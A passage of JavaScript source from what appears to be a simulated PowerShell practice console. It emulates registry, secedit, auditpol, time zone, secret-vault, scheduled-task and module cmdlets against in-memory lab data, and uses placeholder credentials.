    key('HKLM:\\SOFTWARE'); key('HKLM:\\SOFTWARE\\Microsoft'); key('HKLM:\\SOFTWARE\\Microsoft\\Windows'); key('HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion');
    key('HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies');
    key('HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System', [['ConsentPromptBehaviorAdmin', 5, 'DWord'], ['EnableLUA', 1, 'DWord'],
      ['LegalNoticeCaption', '', 'String'], ['LegalNoticeText', '', 'String'], ['DontDisplayLastUserName', 0, 'DWord']]);
    key('HKLM:\\SOFTWARE\\Microsoft\\Windows NT'); 
    key('HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion', [['ProductName', 'Windows Server 2022 Standard', 'String'], ['CurrentBuild', '20348', 'String'], ['DisplayVersion', '21H2', 'String'],
      ['EditionID', 'ServerStandard', 'String'], ['InstallationType', 'Server', 'String'], ['CurrentMajorVersionNumber', 10, 'DWord'], ['CurrentMinorVersionNumber', 0, 'DWord'], ['RegisteredOwner', 'Lab Admin', 'String']]);
    key('HKLM:\\SYSTEM'); key('HKLM:\\SYSTEM\\CurrentControlSet'); key('HKLM:\\SYSTEM\\CurrentControlSet\\Control');
    key('HKLM:\\SYSTEM\\CurrentControlSet\\Control\\TimeZoneInformation', [['TimeZoneKeyName', 'Eastern Standard Time', 'String'], ['Bias', 300, 'DWord'], ['DynamicDaylightTimeDisabled', 0, 'DWord']]);
    key('HKLM:\\SOFTWARE\\Lab'); key('HKLM:\\SOFTWARE\\Lab\\App', [['LogLevel', 'Debug', 'String'], ['Server', 'LAB-SQL01', 'String'], ['Port', 1433, 'DWord']]);
    key('HKCU:\\Software'); key('HKCU:\\Software\\Microsoft');
    this._reg = r; return r;
  };
  Session.prototype.regGet = function (p) { return this.registry()[regKey(p).toLowerCase()] || null; };
  function regItemObj(k, names) {
    var o = { __type: 'PSCustomObject' };
    k.values.forEach(function (v) { if (!names || names.some(function (n) { return wildToRe(n).test(v[0]); })) o[v[0]] = v[1]; });
    var full = k.path.replace(/^HKLM:/, 'HKEY_LOCAL_MACHINE').replace(/^HKCU:/, 'HKEY_CURRENT_USER');
    o.PSPath = 'Microsoft.PowerShell.Core\\Registry::' + full;
    o.PSParentPath = 'Microsoft.PowerShell.Core\\Registry::' + full.substr(0, full.lastIndexOf('\\'));
    o.PSChildName = k.path.split('\\').pop(); o.PSDrive = k.path.substr(0, 4); o.PSProvider = 'Microsoft.PowerShell.Core\\Registry';
    return o;
  }
  function regMissing(p) { return new PSError("Cannot find path '" + regKey(p) + "' because it does not exist."); }
  var _getItemProperty = COMMANDS['get-itemproperty'].impl;
  COMMANDS['get-itemproperty'].impl = function (b, input, ctx) {
    var p = b.get('Path', 0); if (p === undefined) p = b.get('LiteralPath');
    if (!/^(hklm|hkcu|hkey_|microsoft\.powershell\.core\\registry)/i.test(toStr(p))) return _getItemProperty.call(this, b, input, ctx);
    var self = this, out = [], names = b.has('Name') ? toArr(b.get('Name')).map(toStr) : (b.pos.length > 1 ? toArr(b.get('', 1)).map(toStr) : null);
    toArr(p).forEach(function (pp) {
      if (/\\\*$/.test(toStr(pp))) {
        var parent = regKey(toStr(pp).replace(/\\\*$/, '')).toLowerCase(), reg = self.registry();
        if (!reg[parent]) { self.nonTerm('Get-ItemProperty : ' + regMissing(pp).message, ctxFor(b)); return; }
        Object.keys(reg).filter(function (kk) { return kk.indexOf(parent + '\\') === 0 && kk.substr(parent.length + 1).indexOf('\\') < 0; }).sort().forEach(function (kk) { if (reg[kk].values.length) out.push(regItemObj(reg[kk], names)); });
        return;
      }
      var k = self.regGet(pp);
      if (!k) { self.nonTerm('Get-ItemProperty : ' + regMissing(pp).message, ctxFor(b)); return; }
      if (names) names.forEach(function (n) { if (!k.values.some(function (v) { return wildToRe(n).test(v[0]); })) self.nonTerm("Get-ItemProperty : Property " + n + " does not exist at path " + k.path.replace(/^HKLM:/, 'HKEY_LOCAL_MACHINE') + ".", ctxFor(b)); });
      out.push(regItemObj(k, names));
    });
    return out;
  };
  def('Get-ItemPropertyValue', 'Reads just the value of one registry value (or item property).', function (b) {
    var k = this.regGet(b.get('Path', 0)), n = toStr(b.get('Name', 1));
    if (!k) throw new PSError('Get-ItemPropertyValue : ' + regMissing(b.get('Path', 0)).message);
    var v = k.values.filter(function (x) { return x[0].toLowerCase() === n.toLowerCase(); })[0];
    if (!v) throw new PSError('Get-ItemPropertyValue : Property ' + n + ' does not exist at path ' + k.path + '.');
    return v[1];
  });
  function regWrite(session, b, create) {
    var p = b.get('Path', 0), n = toStr(b.get('Name', 1)), val = b.get('Value', 2), k = session.regGet(p);
    var verb = create ? 'New Property' : 'Set Property';
    if (!k) throw new PSError((create ? 'New-ItemProperty' : 'Set-ItemProperty') + ' : ' + regMissing(p).message);
    var type = toStr(b.get('PropertyType') || b.get('Type') || '');
    var ex = k.values.filter(function (x) { return x[0].toLowerCase() === n.toLowerCase(); })[0];
    if (create && ex && !b.sw('Force')) throw new PSError('New-ItemProperty : The property already exists.');
    if (b.sw('WhatIf')) { session.emitText('What if: Performing the operation "' + verb + '" on target "Item: ' + k.path.replace(/^HKLM:/, 'HKEY_LOCAL_MACHINE') + ' Property: ' + n + '".'); return []; }
    if (/dword|qword/i.test(type) || (ex && /dword/i.test(ex[2]) && !type)) val = session.cast('int', val);
    else val = isArr(val) ? val.map(toStr) : toStr(val);
    if (ex) { ex[1] = val; if (type) ex[2] = type; } else k.values.push([n, val, type || 'String']);
    return b.sw('PassThru') || create ? [regItemObj(k, [n])] : [];
  }
  def('Set-ItemProperty', 'Changes a property of an item, such as a registry value.', function (b) { return regWrite(this, b, false); });
  def('New-ItemProperty', 'Creates a new registry value (with -Force, replaces it if it is there).', function (b) { return regWrite(this, b, true); });
  def('Remove-ItemProperty', 'Deletes a registry value.', function (b) {
    var k = this.regGet(b.get('Path', 0)), n = toStr(b.get('Name', 1));
    if (!k) throw new PSError('Remove-ItemProperty : ' + regMissing(b.get('Path', 0)).message);
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Remove Property" on target "Item: ' + k.path + ' Property: ' + n + '".'); return []; }
    var before = k.values.length; k.values = k.values.filter(function (x) { return x[0].toLowerCase() !== n.toLowerCase(); });
    if (k.values.length === before) this.nonTerm('Remove-ItemProperty : Property ' + n + ' does not exist at path ' + k.path + '.', ctxFor(b));
    return [];
  });
  var _testPath = COMMANDS['test-path'].impl;
  COMMANDS['test-path'].impl = function (b, input, ctx) {
    var p = b.get('Path', 0), self = this;
    if (p !== undefined && toArr(p).every(function (x) { return /^(hklm|hkcu):/i.test(toStr(x)); })) return toArr(p).map(function (x) { return !!self.regGet(x); });
    return _testPath.call(this, b, input, ctx);
  };
  var _newItem = COMMANDS['new-item'].impl;
  COMMANDS['new-item'].impl = function (b, input, ctx) {
    var p = b.get('Path', 0);
    if (p !== undefined && /^(hklm|hkcu):/i.test(toStr(p))) {
      var full = regKey(toStr(p) + (b.has('Name') ? '\\' + toStr(b.get('Name')) : '')), r = this.registry();
      if (r[full.toLowerCase()] && !b.sw('Force')) throw new PSError('New-Item : A key at this path already exists.');
      if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "New Item" on target "Item: ' + full + '".'); return []; }
      var parts = full.split('\\');
      for (var i = 2; i <= parts.length; i++) { var kp = parts.slice(0, i).join('\\'); if (!r[kp.toLowerCase()]) r[kp.toLowerCase()] = { path: kp, values: [] }; }
      return [{ __formatted: true, lines: ['', '', '    Hive: ' + parts.slice(0, -1).join('\\').replace(/^HKLM:/, 'HKEY_LOCAL_MACHINE'), '', 'Name                           Property', '----                           --------', parts[parts.length - 1], ''] }];
    }
    return _newItem.call(this, b, input, ctx);
  };

  // ---- secedit, auditpol, tzutil, Set-TimeZone --------------------------------------
  function seceditInf(session) {
    var k = session.regGet('HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System');
    var gv = function (n) { var v = k.values.filter(function (x) { return x[0] === n; })[0]; return v ? v[1] : ''; };
    var text = toArr(gv('LegalNoticeText')).map(toStr).join(',');
    return ['[Unicode]', 'Unicode=yes', '[System Access]', 'MinimumPasswordAge = 1', 'MaximumPasswordAge = 60', 'MinimumPasswordLength = 14', 'PasswordComplexity = 1',
      'LockoutBadCount = 3', '[Event Audit]', 'AuditLogonEvents = 3', 'AuditObjectAccess = 0', '[Registry Values]',
      'MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\EnableLUA=4,' + gv('EnableLUA'),
      'MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\LegalNoticeCaption=1,"' + toStr(gv('LegalNoticeCaption')) + '"',
      'MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\LegalNoticeText=7,' + text,
      '[Version]', 'signature="$CHICAGO$"', 'Revision=1'].join('\r\n') + '\r\n';
  }
  def('secedit', 'Exports, checks or applies security settings from a template file (an older program, not a cmdlet).', function (b) {
    var a = appArgs(this, b).map(function (x) { return x.replace(/^-/, '/'); }), lower = a.map(function (x) { return x.toLowerCase(); });
    var opt = function (name) { var i = lower.indexOf('/' + name); return i >= 0 ? a[i + 1] : undefined; };
    var done = ['', 'The task has completed successfully.', 'See log %windir%\\security\\logs\\scesrv.log for detail info.'];
    if (lower.indexOf('/export') >= 0) {
      var cfg = opt('cfg'); if (!cfg) return ['The syntax of this command is:', '', 'secedit /export [/db filename] [/mergedpolicy] /cfg filename [/areas area1 area2...] [/log filename] [/quiet]'];
      this.writeFile(cfg, seceditInf(this), false); var nd = this.node(cfg); if (nd) nd.enc = 'unicode';
      return done;
    }
    if (lower.indexOf('/configure') >= 0 || lower.indexOf('/validate') >= 0) {
      var cf = opt('cfg') || (lower.indexOf('/validate') >= 0 ? a[lower.indexOf('/validate') + 1] : undefined), src = cf ? this.node(cf) : null;
      if (!src) return ['', 'Error opening template file ' + (cf || '') + '.', 'The system cannot find the file specified.'];
      if (lower.indexOf('/validate') >= 0) return ['', 'The task has completed successfully.'];
      if (!opt('db')) return ['The syntax of this command is:', '', 'secedit /configure /db filename [/cfg filename] [/overwrite] [/areas area1 area2...] [/log filename] [/quiet]'];
      var k = this.regGet('HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System');
      src.content.replace(/\r\n/g, '\n').split('\n').forEach(function (line) {
        var m = /^MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\(\w+)=(\d),(.*)$/i.exec(line.trim());
        if (!m) return;
        var val = m[3]; if (m[2] === '1') val = val.replace(/^"|"$/g, ''); if (m[2] === '4') val = Number(val);
        var ex = k.values.filter(function (x) { return x[0].toLowerCase() === m[1].toLowerCase(); })[0];
        if (ex) ex[1] = val; else k.values.push([m[1], val, m[2] === '4' ? 'DWord' : m[2] === '7' ? 'MultiString' : 'String']);
      });
      return done;
    }
    if (lower.indexOf('/analyze') >= 0) return done;
    return ['The syntax of this command is:', '', 'secedit [/configure | /analyze | /import | /export | /validate | /generaterollback]'];
  }, { app: true });
  Session.prototype.auditPolicy = function () {
    if (!this._audit) this._audit = { 'logon': ['Logon/Logoff', 'Logon', 'Success and Failure'], 'logoff': ['Logon/Logoff', 'Logoff', 'Success'], 'account lockout': ['Logon/Logoff', 'Account Lockout', 'Failure'],
      'file system': ['Object Access', 'File System', 'No Auditing'], 'registry': ['Object Access', 'Registry', 'No Auditing'], 'security group management': ['Account Management', 'Security Group Management', 'Success'],
      'user account management': ['Account Management', 'User Account Management', 'Success and Failure'], 'process creation': ['Detailed Tracking', 'Process Creation', 'No Auditing'] };
    return this._audit;
  };
  def('auditpol', 'Shows or sets the audit policy, which decides what goes in the Security log (an older program, not a cmdlet).', function (b) {
    var raw = appArgs(this, b).join(' ').replace(/:\s+"/g, ':"').replace(/:\s+/g, ':'), pol = this.auditPolicy();
    var sub = /\/subcategory:"?([^"/]+?)"?(?=\s+\/|$)/i.exec(raw), cat = /\/category:"?([^"/]+?)"?(?=\s+\/|$)/i.exec(raw);
    if (/\/get/i.test(raw)) {
      var keys = Object.keys(pol);
      if (sub) { var want = sub[1].toLowerCase().trim(); keys = keys.filter(function (k) { return k === want; }); if (!keys.length) return ['Error 0x00000057 occurred:', 'The parameter is incorrect.']; }
      else if (cat && cat[1] !== '*') { var wc = cat[1].toLowerCase().trim(); keys = keys.filter(function (k) { return pol[k][0].toLowerCase() === wc; }); }
      var lines = ['System audit policy', 'Category/Subcategory                      Setting'], lastCat = '';
      keys.forEach(function (k) { if (pol[k][0] !== lastCat) { lines.push(pol[k][0]); lastCat = pol[k][0]; } lines.push('  ' + pad2(pol[k][1], 40, false) + pol[k][2]); });
      return lines;
    }
    if (/\/set/i.test(raw)) {
      if (!sub) return ['Use /subcategory:"name" with /set, for example: auditpol /set /subcategory:"Logon" /success:enable /failure:enable'];
      var key = sub[1].toLowerCase().trim(); if (!pol[key]) return ['Error 0x00000057 occurred:', 'The parameter is incorrect.'];
      var cur = pol[key][2], s = /success and/i.test(cur) || /^success$/i.test(cur), f = /failure/i.test(cur);
      var sm = /\/success:(enable|disable)/i.exec(raw), fm = /\/failure:(enable|disable)/i.exec(raw);
      if (sm) s = /enable/i.test(sm[1]); if (fm) f = /enable/i.test(fm[1]);
      pol[key][2] = s && f ? 'Success and Failure' : s ? 'Success' : f ? 'Failure' : 'No Auditing';
      return ['The command was successfully executed.'];
    }
    return ['Usage: AuditPol command [<sub-command><options>]', '', 'Commands (only one command permitted per execution)', '  /?               Help (context-sensitive)', '  /get             Displays the current audit policy.', '  /set             Sets the audit policy.'];
  }, { app: true });
  var TZ_NAMES = { 'eastern standard time': '(UTC-05:00) Eastern Time (US & Canada)', 'central standard time': '(UTC-06:00) Central Time (US & Canada)',
    'mountain standard time': '(UTC-07:00) Mountain Time (US & Canada)', 'pacific standard time': '(UTC-08:00) Pacific Time (US & Canada)', 'utc': '(UTC) Coordinated Universal Time' };
  Session.prototype.setTz = function (id) {
    var k = TZ_NAMES[toStr(id).toLowerCase()];
    if (!k) return false;
    var nice = Object.keys(TZ_NAMES).filter(function (x) { return x === toStr(id).toLowerCase(); })[0].replace(/\b\w/g, function (c) { return c.toUpperCase(); }).replace('Utc', 'UTC');
    this.tzId = nice;
    var reg = this.regGet('HKLM:\\SYSTEM\\CurrentControlSet\\Control\\TimeZoneInformation'); reg.values[0][1] = nice;
    return true;
  };
  var _getTz = COMMANDS['get-timezone'].impl;
  COMMANDS['get-timezone'].impl = function (b, input, ctx) {
    var r = _getTz.call(this, b, input, ctx);
    if (this.tzId && !b.sw('ListAvailable')) { r.Id = this.tzId; r.StandardName = this.tzId; r.DaylightName = this.tzId.replace('Standard', 'Daylight'); r.DisplayName = TZ_NAMES[this.tzId.toLowerCase()]; }
    return r;
  };
  def('Set-TimeZone', 'Changes the time zone.', function (b) {
    var id = b.get('Id', 0); if (id === undefined) id = b.get('Name');
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Set-TimeZone" on target "' + toStr(id) + '".'); return []; }
    if (!this.setTz(id)) throw new PSError("Set-TimeZone : The time zone '" + toStr(id) + "' was not found. Get-TimeZone -ListAvailable lists the names.");
    return b.sw('PassThru') ? COMMANDS['get-timezone'].impl.call(this, { sw: function () { return false; }, get: function () { return undefined; }, has: function () { return false; } }) : [];
  });
  def('tzutil', 'Shows or sets the time zone (an older program, not a cmdlet).', function (b) {
    var a = appArgs(this, b), lower = a.map(function (x) { return x.toLowerCase().replace(/^-/, '/'); });
    if (lower.indexOf('/g') >= 0) return (this.tzId || 'Eastern Standard Time');
    if (lower.indexOf('/s') >= 0) { var id = a.slice(lower.indexOf('/s') + 1).join(' '); if (!this.setTz(id)) return ['Error: Invalid time zone identifier: \'' + id + '\'.']; return []; }
    if (lower.indexOf('/l') >= 0) return Object.keys(TZ_NAMES).map(function (k) { return TZ_NAMES[k]; });
    return ['Windows Time Zone Utility', '', 'Usage:', 'TZUTIL </? | /g | /s TimeZoneID[_dstoff] | /l>'];
  }, { app: true });

  // ---- credentials and secrets ------------------------------------------------------
  function secure(plain) { return { __type: 'SecureString', Length: plain.length, __plain: plain }; }
  function credential(user, plain) { return { __type: 'PSCredential', UserName: user, Password: secure(plain) }; }
  def('Get-Credential', 'Asks for a user name and password and keeps the password encrypted. (Simulated: no window opens.)', function (b) {
    var user = toStr(b.get('UserName', 0) || b.get('Credential') || 'LAB\\' + this.user);
    this.emitText('(Practice console: a real window would ask for the password for ' + user + ' here. Pretending you typed one.)', 'note');
    return credential(user, '(the password you typed)');
  });
  def('ConvertTo-SecureString', 'Turns text into a SecureString (encrypted in memory).', function (b) {
    var s = toStr(b.get('String', 0));
    if (b.sw('AsPlainText') && !b.sw('Force')) throw new PSError('ConvertTo-SecureString : The system cannot protect plain text input. To suppress this warning and convert the plain text to a SecureString, reissue the command specifying the Force parameter.');
    return secure(s);
  });
  def('ConvertFrom-SecureString', 'Turns a SecureString into encrypted text that only this user on this computer can turn back.', function (b, input) {
    var v = b.get('SecureString', 0); if (v === undefined && input) v = input[0];
    if (!v || v.__type !== 'SecureString') throw new PSError('ConvertFrom-SecureString needs a SecureString.');
    return '01000000d08c9ddf0115d1118c7a00c04fc297eb01000000' + fakeHash(v.__plain, 40).toLowerCase();
  });
  Session.prototype.vault = function () {
    if (!this._vault) this._vault = {
      labapikey: { Name: 'LabApiKey', Type: 'SecureString', value: secure('lab-api-key-not-real'), Metadata: 'Key for the lab web API' },
      labsvc: { Name: 'LabSvc', Type: 'PSCredential', value: credential('LAB\\svc-report', 'not-a-real-password'), Metadata: 'Service account for the report' }
    };
    return this._vault;
  };
  var VAULT = 'LabVault';
  function vaultCheck(session, b) { var v = b.get('Vault'); if (v !== undefined && toStr(v).toLowerCase() !== VAULT.toLowerCase()) throw new PSError("Unable to find secret vault '" + toStr(v) + "'. Get-SecretVault lists the vaults."); }
  def('Get-SecretVault', 'Lists the secret vaults registered for this user (SecretManagement module).', function () {
    return { __type: 'PSCustomObject', Name: VAULT, ModuleName: 'Microsoft.PowerShell.SecretStore', IsDefaultVault: true };
  });
  def('Get-SecretInfo', 'Lists the secrets in a vault by name and type, without their values (SecretManagement module).', function (b) {
    vaultCheck(this, b); var v = this.vault(), name = b.get('Name', 0), re = name === undefined ? /.*/ : wildToRe(name);
    return Object.keys(v).filter(function (k) { return re.test(v[k].Name); }).map(function (k) { return { __type: 'PSCustomObject', Name: v[k].Name, Type: v[k].Type, VaultName: VAULT }; });
  });
  def('Get-Secret', 'Reads a secret from a vault (SecretManagement module). Passwords and keys come back as a SecureString unless you ask for plain text.', function (b) {
    vaultCheck(this, b); var n = toStr(b.get('Name', 0)), s = this.vault()[n.toLowerCase()];
    if (!s) throw new PSError("Get-Secret : The secret " + n + " was not found.");
    if (b.sw('AsPlainText')) return s.Type === 'PSCredential' ? s.value : s.value.__plain;
    return s.value;
  });
  def('Set-Secret', 'Saves a secret in a vault (SecretManagement module).', function (b) {
    vaultCheck(this, b); var n = toStr(b.get('Name', 0)), val = b.get('Secret', 1); if (val === undefined) val = b.get('SecureStringSecret');
    if (val === undefined) { this.emitText('(Practice console: a real window would ask for the secret value here. Pretending you typed one.)', 'note'); val = secure('(the secret you typed)'); }
    var type = val && val.__type === 'PSCredential' ? 'PSCredential' : val && val.__type === 'SecureString' ? 'SecureString' : 'String';
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Write secret ' + n + '" on target "' + VAULT + '".'); return []; }
    this.vault()[n.toLowerCase()] = { Name: n, Type: type, value: type === 'String' ? toStr(val) : val };
    return [];
  });
  def('Remove-Secret', 'Deletes a secret from a vault (SecretManagement module).', function (b) {
    vaultCheck(this, b); var n = toStr(b.get('Name', 0)), v = this.vault();
    if (!v[n.toLowerCase()]) throw new PSError('Remove-Secret : The secret ' + n + ' was not found.');
    delete v[n.toLowerCase()]; return [];
  });

  // ---- scheduled tasks ----------------------------------------------------------------
  def('New-ScheduledTaskAction', 'Describes what a scheduled task runs.', function (b) {
    return { __type: 'PSCustomObject', Execute: toStr(b.get('Execute', 0)), Arguments: b.has('Argument') ? toStr(b.get('Argument')) : '', WorkingDirectory: b.has('WorkingDirectory') ? toStr(b.get('WorkingDirectory')) : '', __taskAction: true };
  });
  def('New-ScheduledTaskTrigger', 'Describes when a scheduled task runs.', function (b) {
    var at = b.get('At'), kind = b.sw('Daily') ? 'Daily' : b.sw('Weekly') ? 'Weekly' : b.sw('AtStartup') ? 'AtStartup' : b.sw('AtLogOn') ? 'AtLogOn' : 'Once';
    var when = at === undefined ? null : (isDate(at) ? at : this.cast('datetime', toStr(at).match(/^\d{1,2}(:\d\d)?\s*(am|pm)?$/i) ? new Date().toDateString() + ' ' + toStr(at).replace(/(\d)(am|pm)/i, '$1 $2') : at));
    if ((kind === 'Daily' || kind === 'Weekly' || kind === 'Once') && !when) throw new PSError('New-ScheduledTaskTrigger : Parameter set cannot be resolved. A ' + kind + ' trigger needs -At, like -At 6:00AM.');
    return { __type: 'PSCustomObject', Kind: kind, StartBoundary: when, DaysInterval: kind === 'Daily' ? Number(b.get('DaysInterval') || 1) : null, DaysOfWeek: b.has('DaysOfWeek') ? toArr(b.get('DaysOfWeek')).map(toStr) : null, Enabled: true, __taskTrigger: true };
  });
  def('New-ScheduledTaskPrincipal', 'Describes which account a scheduled task runs as.', function (b) {
    var user = toStr(b.get('UserId', 0) || b.get('GroupId') || 'LAB\\' + this.user), lt = toStr(b.get('LogonType') || 'Interactive');
    if (/\$$/.test(user) && !/^password$/i.test(lt)) this.warn('A group managed service account (a name ending in $) needs -LogonType Password. Windows then fetches its password from Active Directory, so you never type one.');
    return { __type: 'PSCustomObject', UserId: user, LogonType: lt, RunLevel: toStr(b.get('RunLevel') || 'Limited'), __taskPrincipal: true };
  });
  def('New-ScheduledTaskSettingsSet', 'Describes extra settings for a scheduled task, like how long it may run.', function (b) {
    return { __type: 'PSCustomObject', ExecutionTimeLimit: b.has('ExecutionTimeLimit') ? toStr(b.get('ExecutionTimeLimit')) : 'PT72H', StartWhenAvailable: b.sw('StartWhenAvailable'), __taskSettings: true };
  });
  Session.prototype.tasks = function () {
    if (!this._tasks) this._tasks = [
      { __type: 'ScheduledTask', TaskPath: '\\Microsoft\\Windows\\Defrag\\', TaskName: 'ScheduledDefrag', State: 'Ready', Description: 'Optimizes local drives.', __action: null, __principal: { UserId: 'SYSTEM', LogonType: 'ServiceAccount' }, __last: daysAgo(6, 1), __result: 0 },
      { __type: 'ScheduledTask', TaskPath: '\\Microsoft\\Windows\\WindowsUpdate\\', TaskName: 'Scheduled Start', State: 'Ready', Description: 'Starts Windows Update.', __action: null, __principal: { UserId: 'SYSTEM', LogonType: 'ServiceAccount' }, __last: daysAgo(1, 3), __result: 0 }
    ];
    return this._tasks;
  };
  function findTasks(session, b, needOne) {
    var name = b.get('TaskName', 0), path = b.get('TaskPath'), list = session.tasks();
    if (b.has('InputObject')) return toArr(b.get('InputObject'));
    if (name !== undefined) { var re = wildToRe(name); list = list.filter(function (t) { return re.test(t.TaskName); }); }
    if (path !== undefined) { var pr = wildToRe(path); list = list.filter(function (t) { return pr.test(t.TaskPath); }); }
    if (!list.length && (name !== undefined || needOne)) throw new PSError("No MSFT_ScheduledTask objects found with property 'TaskName' equal to '" + toStr(name) + "'. Verify the value of the property and retry.");
    return list;
  }
  def('Register-ScheduledTask', 'Creates a scheduled task from an action, a trigger and an account.', function (b) {
    var name = toStr(b.get('TaskName', 0)), path = toStr(b.get('TaskPath') || '\\');
    if (!/\\$/.test(path)) path += '\\'; if (!/^\\/.test(path)) path = '\\' + path;
    var action = b.get('Action'), trigger = b.get('Trigger'), principal = b.get('Principal');
    if (!action) throw new PSError('Register-ScheduledTask : Cannot validate argument on parameter \'Action\'. Make an action with New-ScheduledTaskAction and pass it with -Action.');
    if (b.has('Password')) this.warn('A password typed into Register-ScheduledTask ends up in your history and maybe a transcript. Use a gMSA (-Principal with -LogonType Password) or SYSTEM instead.');
    var user = b.has('User') ? toStr(b.get('User')) : (principal ? principal.UserId : 'LAB\\' + this.user);
    var list = this.tasks();
    if (list.some(function (t) { return t.TaskName.toLowerCase() === name.toLowerCase() && t.TaskPath.toLowerCase() === path.toLowerCase(); }) && !b.sw('Force'))
      throw new PSError('Register-ScheduledTask : Cannot create a file when that file already exists. (Add -Force to replace the task.)');
    list = this._tasks = list.filter(function (t) { return !(t.TaskName.toLowerCase() === name.toLowerCase() && t.TaskPath.toLowerCase() === path.toLowerCase()); });
    var t = { __type: 'ScheduledTask', TaskPath: path, TaskName: name, State: 'Ready', Description: b.has('Description') ? toStr(b.get('Description')) : '', Author: 'LAB\\' + this.user,
      __action: toArr(action)[0], __trigger: trigger ? toArr(trigger)[0] : null, __principal: principal || { UserId: user, LogonType: b.has('Password') ? 'Password' : 'Interactive' }, __last: null, __result: 267011 };
    list.push(t);
    return t;
  });
  def('Get-ScheduledTask', 'Lists scheduled tasks.', function (b) { return findTasks(this, b, false); });
  def('Get-ScheduledTaskInfo', 'Shows when a scheduled task last ran, its result and when it runs next.', function (b, input) {
    var list = input ? flat(input) : findTasks(this, b, true);
    return list.map(function (t) {
      var next = null, tr = t.__trigger;
      if (tr && tr.StartBoundary) { next = new Date(tr.StartBoundary.getTime()); var now = new Date(); while (next < now) next.setDate(next.getDate() + (tr.Kind === 'Weekly' ? 7 : (tr.DaysInterval || 1))); }
      return { __type: 'PSCustomObject', LastRunTime: t.__last || new Date(1999, 10, 30), LastTaskResult: t.__result, NextRunTime: next, NumberOfMissedRuns: 0, TaskName: t.TaskName, TaskPath: t.TaskPath, PSComputerName: '' };
    });
  });
  def('Start-ScheduledTask', 'Runs a scheduled task now. It runs in the background, so nothing shows here: check Get-ScheduledTaskInfo and its log.', function (b, input) {
    var self = this;
    (input ? flat(input) : findTasks(this, b, true)).forEach(function (t) {
      t.__last = new Date();
      var act = t.__action, args = act ? act.Arguments : '', m = /-File\s+("([^"]+)"|'([^']+)'|(\S+))/i.exec(args || '');
      if (!act || !/powershell(\.exe)?$/i.test(act.Execute.replace(/"/g, '')) || !m) { t.__result = act ? 0 : 0; return; }
      var file = m[2] || m[3] || m[4], nd = self.node(file);
      if (!nd) { t.__result = 2147942402; return; }  // 0x80070002, file not found
      var mark = self.out.length, errs = self.errCount || 0, savedVars = self.vars, savedFns = self.functions;
      self.vars = Object.create(savedVars); self.vars['env:username'] = toStr(t.__principal.UserId).split('\\').pop();
      self.functions = Object.create(savedFns || null);
      self._inTask = true;
      try { self.runSub(nd.content); t.__result = 0; }
      catch (ex) { t.__result = ex instanceof ExitSignal ? ex.code : 1; }
      finally { self._inTask = false; self.out.length = mark; self.vars = savedVars; self.functions = savedFns; }
    });
    return [];
  });
  def('Disable-ScheduledTask', 'Stops a scheduled task from running until you enable it again.', function (b) { return findTasks(this, b, true).map(function (t) { t.State = 'Disabled'; return t; }); });
  def('Enable-ScheduledTask', 'Lets a disabled scheduled task run again.', function (b) { return findTasks(this, b, true).map(function (t) { t.State = 'Ready'; return t; }); });
  def('Unregister-ScheduledTask', 'Deletes a scheduled task.', function (b) {
    var gone = findTasks(this, b, true);
    if (b.sw('WhatIf')) { var me = this; gone.forEach(function (t) { me.emitText('What if: Performing the operation "Delete" on target "' + t.TaskPath + t.TaskName + '".'); }); return []; }
    this._tasks = this.tasks().filter(function (t) { return gone.indexOf(t) < 0; });
    return [];
  });

  // ---- modules ---------------------------------------------------------------------------
  Session.prototype.modulePaths = function () { return [this.home + '\\Documents\\WindowsPowerShell\\Modules', 'C:\\Program Files\\WindowsPowerShell\\Modules', 'C:\\Windows\\system32\\WindowsPowerShell\\v1.0\\Modules']; };
  function psd1Value(text, key) {
    var m = new RegExp('^\\s*' + key + '\\s*=\\s*(.+)$', 'im').exec(text);
    if (!m) return null;
    var v = m[1].trim();
    if (/^@\(/.test(v)) { var end = text.indexOf(')', text.indexOf(m[0]) + m[0].indexOf('@(')); v = text.substring(text.indexOf(m[0]) + m[0].indexOf('@(') + 2, end); return (v.match(/'[^']*'|"[^"]*"/g) || []).map(function (s) { return s.slice(1, -1); }); }
    var items = v.match(/'[^']*'|"[^"]*"/g);
    if (items && items.length > 1) return items.map(function (s) { return s.slice(1, -1); });
    if (items) return items[0].slice(1, -1);
    return v;
  }
  Session.prototype.loadModule = function (spec, b) {
    var self = this, s = toStr(spec), file = null;
    if (/[\\\/]/.test(s) || /\.ps[dm]1$/i.test(s)) {
      var nd = this.node(s);
      if (nd && nd.type === 'dir') { var leaf = nd.path.split('\\').pop(); file = this.node(nd.path + '\\' + leaf + '.psd1') || this.node(nd.path + '\\' + leaf + '.psm1'); }
      else file = nd;
    } else {
      this.modulePaths().some(function (mp) { file = self.node(mp + '\\' + s + '\\' + s + '.psd1') || self.node(mp + '\\' + s + '\\' + s + '.psm1'); return !!file; });
    }
    if (!file) return null;
    var manifest = null, psm = file;
    if (/\.psd1$/i.test(file.path)) {
      manifest = file.content;
      var root = psd1Value(manifest, 'RootModule') || psd1Value(manifest, 'ModuleToProcess');
      if (!root) throw new PSError("Import-Module : The module manifest '" + file.path + "' has no RootModule, so there is no code to load.");
      psm = this.node(file.path.substr(0, file.path.lastIndexOf('\\')) + '\\' + root);
      if (!psm) throw new PSError("Import-Module : The root module '" + root + "' named in " + file.path + " was not found next to the manifest.");
    }
    var name = file.path.split('\\').pop().replace(/\.ps[dm]1$/i, '');
    var keepVars = this.vars, keepFns = this.functions || {}, made = Object.create(null);
    this.vars = Object.create(keepVars); this.functions = made; this._moduleExports = null; this._inModule = true;
    try { this.runSub(psm.content); }
    finally { this.vars = keepVars; this.functions = keepFns; this._inModule = false; }
